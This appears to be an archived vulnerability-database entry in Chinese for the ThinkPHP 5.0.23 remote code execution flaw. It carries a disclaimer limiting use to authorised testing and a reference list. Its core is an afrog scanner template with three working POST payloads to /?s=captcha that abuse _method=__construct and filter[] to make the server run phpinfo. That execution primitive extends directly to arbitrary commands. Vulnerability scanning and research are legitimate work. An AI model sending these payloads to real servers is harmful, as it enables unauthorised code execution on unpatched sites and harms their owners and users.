---
title: 'thinkphp-5023-rce: ThinkPHP 5.0.23 RCE'
cve: ''
severity: 高危
type: ''
vendor: 5none
product: ThinkPHP 5.0.23
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5023-rce.yaml
biupoc_url: https://poc.biu.life/ti/lfs109bnmal84cREyeATi8cvf-fsb7VPDMFB8vPlgM1yDwuIYWMFyMmhYaX1wFwmYm5pymud21pxGvAF
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.exploit-db.com/exploits/45978
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-23-rce.html
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/thinkphp-5023-rce.yaml
- https://fortiguard.fortinet.com/outbreak-alert/html/thinkphp-rce
- https://www.exploit-db.com/exploits/46150
- https://blog.thinkphp.cn/869075
---

# thinkphp-5023-rce: ThinkPHP 5.0.23 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lfs109bnmal84cREyeATi8cvf-fsb7VPDMFB8vPlgM1yDwuIYWMFyMmhYaX1wFwmYm5pymud21pxGvAF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 5.0.23
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thinkphp5 5.0(<5.0.24) Remote Code Execution.

## PoC

```yaml
id: thinkphp-5023-rce

info:
  name: ThinkPHP 5.0.23 RCE
  author: dr_set
  severity: critical
  description: Thinkphp5 5.0(<5.0.24) Remote Code Execution.
  reference: 
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/5.0.23-rce

rules:
    r0:
        request:
            method: POST
            path: /?s=captcha&test=-1
            body: |
                _method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r1:
        request:
            method: POST
            path: /?s=captcha&test=-1
            body: |
                _method=__ConStruct&method=get&filter[]=call_user_func&get[0]=phpinfo
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
    r2:
        request:
            method: POST
            path: /?s=captcha&test=-1
            body: |
                _method=__construct&filter[]=phpinfo&method=GET&get[]=1
        expression: response.status == 200 && response.body.bcontains(b'PHP Extension') && response.body.bcontains(b'PHP Version') && r'>PHP Version <\/td><td class="v">([0-9.]+)'.bmatches(response.body)
expression: r0() || r1() || r2()
```

独立文件：[`pocs/2025/2025_thinkphp-5023-rce-thinkphp-5-0-23-rce.yaml`](../../pocs/2025/2025_thinkphp-5023-rce-thinkphp-5-0-23-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5023-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.exploit-db.com/exploits/45978
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-23-rce.html
- https://github.com/mastersir-lab/nuclei-yaml-poc/blob/main/thinkphp-5023-rce.yaml
- https://fortiguard.fortinet.com/outbreak-alert/html/thinkphp-rce
- https://www.exploit-db.com/exploits/46150
- https://blog.thinkphp.cn/869075
